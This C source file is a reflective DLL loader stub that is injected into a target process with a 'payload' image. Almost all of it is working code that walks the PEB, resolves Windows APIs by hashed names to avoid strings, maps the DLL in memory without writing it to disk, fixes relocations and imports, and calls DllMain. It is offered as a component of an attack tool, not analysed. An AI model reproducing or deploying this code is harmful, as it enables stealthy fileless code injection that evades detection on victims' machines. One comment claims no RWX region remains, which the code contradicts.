/*
 * reflective_stub.c — position-independent reflective loader stub.
 *
 * This file is NOT linked into the payload. It is compiled separately with
 * -fPIC -fno-stack-protector and its .text section is extracted to a raw
 * blob, then embedded into the loader. The blob runs inside the target
 * process: it receives the in-memory DLL image as its argument, manually maps
 * that image, resolves its imports, and calls DllMain. No DLL ever touches
 * the disk.
 *
 * The code must stay position-independent: no absolute addresses, no global
 * or static storage, no string literals (they live in .rdata, which is not
 * extracted). Everything the stub needs is resolved by DJB2 hash from the PEB.
 */
#include <windows.h>

/* DJB2 hash of an ASCII name, used to reference functions without strings. */
static unsigned int stub_hash(const char *name) {
    unsigned int h = 5381U;
    while (*name != '\0') {
        h = (h * 33U) + (unsigned int)(unsigned char)*name;
        name++;
    }
    return h;
}

/* DJB2 hash of a wide module name, lowercasing ASCII A-Z. */
static unsigned int stub_hash_wide(const wchar_t *name, unsigned short chars) {
    unsigned int h = 5381U;
    unsigned short i = 0U;
    while (i < chars && name[i] != L'\0') {
        wchar_t c = name[i];
        if (c >= L'A' && c <= L'Z') {
            c = (wchar_t)(c + (L'a' - L'A'));
        }
        h = (h * 33U) + (unsigned int)c;
        i++;
    }
    return h;
}

/* x86_64 native structures used to walk the PEB loader list. */
typedef struct stub_unicode_s {
    unsigned short length;
    unsigned short max_length;
    unsigned int padding;
    const wchar_t *buffer;
} stub_unicode_s;

typedef struct stub_list_s {
    struct stub_list_s *flink;
    struct stub_list_s *blink;
} stub_list_s;

typedef struct stub_ldr_s {
    stub_list_s in_load_order;
    stub_list_s in_memory_order;
    stub_list_s in_init_order;
    void *dll_base;
    void *entry_point;
    unsigned int size_of_image;
    unsigned int padding;
    stub_unicode_s full_name;
    stub_unicode_s base_name;
} stub_ldr_s;

/* Hash constants (generated at build time; see scripts/gen_reflective_stub.py). */
#define STUB_H_KERNEL32 0x7040EE75u
#define STUB_H_LOADLIBRARYA 0x5FBFF0FBu
#define STUB_H_GETPROCADDRESS 0xCF31BB1Fu
#define STUB_H_VIRTUALALLOC 0x382C0F97u
#define STUB_H_VIRTUALPROTECT 0x844FF18Du
#define STUB_H_DLLMAIN 0x79F31EC6u

typedef void *(WINAPI *stub_load_library_a_fn)(const char *);
typedef void *(WINAPI *stub_get_proc_address_fn)(void *, const char *);
typedef void *(WINAPI *stub_virtual_alloc_fn)(void *, SIZE_T, DWORD, DWORD);
typedef BOOL(WINAPI *stub_virtual_protect_fn)(void *, SIZE_T, DWORD, DWORD *);

static void *stub_peb_ldr(void) {
    void *peb = NULL;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    return peb == NULL ? NULL : *(void **)((char *)peb + 0x18);
}

static void *stub_find_module(unsigned int module_hash) {
    void *ldr = stub_peb_ldr();
    if (ldr == NULL) {
        return NULL;
    }

    stub_list_s *head = (stub_list_s *)((char *)ldr + 0x20);
    stub_list_s *cur = head->flink;
    while (cur != head) {
        stub_ldr_s *entry = (stub_ldr_s *)((char *)cur - 0x10);
        if (entry->base_name.buffer != NULL && entry->base_name.length != 0U) {
            const unsigned short chars = (unsigned short)(entry->base_name.length / 2U);
            if (stub_hash_wide(entry->base_name.buffer, chars) == module_hash) {
                return entry->dll_base;
            }
        }
        cur = cur->flink;
    }

    return NULL;
}

static void *stub_find_export(void *module, unsigned int func_hash) {
    if (module == NULL) {
        return NULL;
    }

    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)module;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }

    const IMAGE_NT_HEADERS *nt =
        (const IMAGE_NT_HEADERS *)((const char *)module + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        return NULL;
    }

    const IMAGE_DATA_DIRECTORY *dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dir->VirtualAddress == 0U || dir->Size == 0U) {
        return NULL;
    }

    const IMAGE_EXPORT_DIRECTORY *exports =
        (const IMAGE_EXPORT_DIRECTORY *)((const char *)module + dir->VirtualAddress);
    const DWORD *names = (const DWORD *)((const char *)module + exports->AddressOfNames);
    const WORD *ordinals = (const WORD *)((const char *)module + exports->AddressOfNameOrdinals);
    const DWORD *functions = (const DWORD *)((const char *)module + exports->AddressOfFunctions);

    for (DWORD i = 0U; i < exports->NumberOfNames; i++) {
        const char *name = (const char *)module + names[i];
        if (stub_hash(name) == func_hash) {
            return (void *)((char *)module + functions[ordinals[i]]);
        }
    }

    return NULL;
}

static void *stub_resolve(unsigned int module_hash, unsigned int func_hash) {
    return stub_find_export(stub_find_module(module_hash), func_hash);
}

/*
 * Resolve the kernel32 functions the loader needs. LoadLibraryA is used to
 * load dependency modules during import resolution; GetProcAddress to resolve
 * each import; VirtualAlloc to allocate the image; VirtualProtect to set the
 * final page permissions.
 */
static void stub_resolve_apis(stub_load_library_a_fn *load_library,
                              stub_get_proc_address_fn *get_proc_address,
                              stub_virtual_alloc_fn *virtual_alloc,
                              stub_virtual_protect_fn *virtual_protect) {
    union {
        void *ptr;
        stub_load_library_a_fn fn;
    } l = {0};
    union {
        void *ptr;
        stub_get_proc_address_fn fn;
    } g = {0};
    union {
        void *ptr;
        stub_virtual_alloc_fn fn;
    } a = {0};
    union {
        void *ptr;
        stub_virtual_protect_fn fn;
    } p = {0};

    l.ptr = stub_resolve(STUB_H_KERNEL32, STUB_H_LOADLIBRARYA);
    g.ptr = stub_resolve(STUB_H_KERNEL32, STUB_H_GETPROCADDRESS);
    a.ptr = stub_resolve(STUB_H_KERNEL32, STUB_H_VIRTUALALLOC);
    p.ptr = stub_resolve(STUB_H_KERNEL32, STUB_H_VIRTUALPROTECT);

    *load_library = l.fn;
    *get_proc_address = g.fn;
    *virtual_alloc = a.fn;
    *virtual_protect = p.fn;
}

static BOOL stub_fix_relocations(void *image_base, const IMAGE_NT_HEADERS *nt,
                                 ULONG_PTR delta) {
    const IMAGE_DATA_DIRECTORY *reloc =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (reloc->VirtualAddress == 0U || delta == 0UL) {
        return TRUE;
    }

    const IMAGE_BASE_RELOCATION *block =
        (const IMAGE_BASE_RELOCATION *)((const char *)image_base + reloc->VirtualAddress);
    DWORD size = 0U;
    while (size < reloc->Size) {
        const DWORD count = (block->SizeOfBlock - (DWORD)sizeof(IMAGE_BASE_RELOCATION)) / 2U;
        const WORD *entries = (const WORD *)((const char *)block + sizeof(IMAGE_BASE_RELOCATION));
        for (DWORD i = 0U; i < count; i++) {
            const WORD entry = entries[i];
            if ((entry >> 12) == IMAGE_REL_BASED_DIR64) {
                ULONG_PTR *addr =
                    (ULONG_PTR *)((char *)image_base + block->VirtualAddress + (entry & 0xFFFU));
                *addr += delta;
            }
        }
        size += block->SizeOfBlock;
        block = (const IMAGE_BASE_RELOCATION *)((const char *)block + block->SizeOfBlock);
    }

    return TRUE;
}

static BOOL stub_resolve_imports(void *image_base, const IMAGE_NT_HEADERS *nt,
                                 stub_load_library_a_fn load_library,
                                 stub_get_proc_address_fn get_proc_address) {
    const IMAGE_DATA_DIRECTORY *import =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (import->VirtualAddress == 0U) {
        return TRUE;
    }

    const IMAGE_IMPORT_DESCRIPTOR *desc =
        (const IMAGE_IMPORT_DESCRIPTOR *)((const char *)image_base + import->VirtualAddress);
    while (desc->Name != 0U) {
        const char *module_name = (const char *)image_base + desc->Name;
        void *module = load_library(module_name);
        if (module == NULL) {
            return FALSE;
        }

        const ULONG_PTR *thunk = (const ULONG_PTR *)((const char *)image_base + desc->FirstThunk);
        const ULONG_PTR *orig = desc->OriginalFirstThunk != 0U
                                    ? (const ULONG_PTR *)((const char *)image_base +
                                                          desc->OriginalFirstThunk)
                                    : thunk;
        for (DWORD i = 0U; orig[i] != 0UL; i++) {
            void *fn = NULL;
            if (orig[i] & 0x8000000000000000ULL) {
                /* Import by ordinal. */
                fn = get_proc_address(module, (const char *)(orig[i] & 0xFFFFULL));
            } else {
                const IMAGE_IMPORT_BY_NAME *by_name =
                    (const IMAGE_IMPORT_BY_NAME *)((const char *)image_base + orig[i]);
                fn = get_proc_address(module, (const char *)by_name->Name);
            }
            if (fn == NULL) {
                return FALSE;
            }
            *(ULONG_PTR *)((char *)image_base + desc->FirstThunk + i * sizeof(ULONG_PTR)) =
                (ULONG_PTR)fn;
        }

        desc++;
    }

    return TRUE;
}

/*
 * Reflective loader entry point. The loader injects this blob followed by the
 * raw DLL image, and passes the DLL image address as lpParameter. This maps
 * the DLL into fresh memory, fixes it up, and invokes DllMain.
 */
DWORD WINAPI reflective_loader(LPVOID dll_image) {
    if (dll_image == NULL) {
        return 1U;
    }

    stub_load_library_a_fn load_library = NULL;
    stub_get_proc_address_fn get_proc_address = NULL;
    stub_virtual_alloc_fn virtual_alloc = NULL;
    stub_virtual_protect_fn virtual_protect = NULL;
    stub_resolve_apis(&load_library, &get_proc_address, &virtual_alloc, &virtual_protect);
    if (load_library == NULL || get_proc_address == NULL || virtual_alloc == NULL) {
        return 1U;
    }

    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)dll_image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return 1U;
    }

    const IMAGE_NT_HEADERS *nt =
        (const IMAGE_NT_HEADERS *)((const char *)dll_image + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        return 1U;
    }

    void *image_base = virtual_alloc(NULL, nt->OptionalHeader.SizeOfImage,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (image_base == NULL) {
        return 1U;
    }

    /* Copy headers, then each section. */
    for (SIZE_T i = 0U; i < (SIZE_T)nt->OptionalHeader.SizeOfHeaders; i++) {
        ((char *)image_base)[i] = ((const char *)dll_image)[i];
    }
    const IMAGE_SECTION_HEADER *section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0U; i < nt->FileHeader.NumberOfSections; i++) {
        const char *src = (const char *)dll_image + section[i].PointerToRawData;
        char *dst = (char *)image_base + section[i].VirtualAddress;
        for (DWORD j = 0U; j < section[i].SizeOfRawData; j++) {
            dst[j] = src[j];
        }
    }

    const ULONG_PTR delta = (ULONG_PTR)image_base - (ULONG_PTR)nt->OptionalHeader.ImageBase;
    (void)stub_fix_relocations(image_base, nt, delta);
    if (!stub_resolve_imports(image_base, nt, load_library, get_proc_address)) {
        return 1U;
    }

    if (virtual_protect != NULL && nt->OptionalHeader.SizeOfHeaders != 0U) {
        DWORD old = 0U;
        (void)virtual_protect(image_base, nt->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &old);
    }

    /* Apply each section's own permissions: no RWX region stays mapped. */
    if (virtual_protect != NULL) {
        for (WORD i = 0U; i < nt->FileHeader.NumberOfSections; i++) {
            DWORD prot = PAGE_READONLY;
            if ((section[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0U) {
                prot = ((section[i].Characteristics & IMAGE_SCN_MEM_WRITE) != 0U)
                           ? PAGE_EXECUTE_READWRITE
                           : PAGE_EXECUTE_READ;
            } else if ((section[i].Characteristics & IMAGE_SCN_MEM_WRITE) != 0U) {
                prot = PAGE_READWRITE;
            }
            DWORD old = 0U;
            (void)virtual_protect((char *)image_base + section[i].VirtualAddress,
                                  (SIZE_T)section[i].Misc.VirtualSize, prot, &old);
        }
    }

    /*
     * Call the exported DllMain directly instead of the CRT entry point
     * (DllMainCRTStartup). The CRT entry skips the user DllMain for a
     * reflectively mapped image whose __proc_attached BSS global is zero.
     */
    typedef BOOL(WINAPI * dll_main_fn)(void *, DWORD, void *);
    union {
        void *ptr;
        dll_main_fn fn;
    } entry = {0};
    entry.ptr = stub_find_export(image_base, STUB_H_DLLMAIN);
    if (entry.ptr == NULL) {
        return 1U;
    }

    (void)entry.fn(image_base, DLL_PROCESS_ATTACH, NULL);
    return 0U;
}
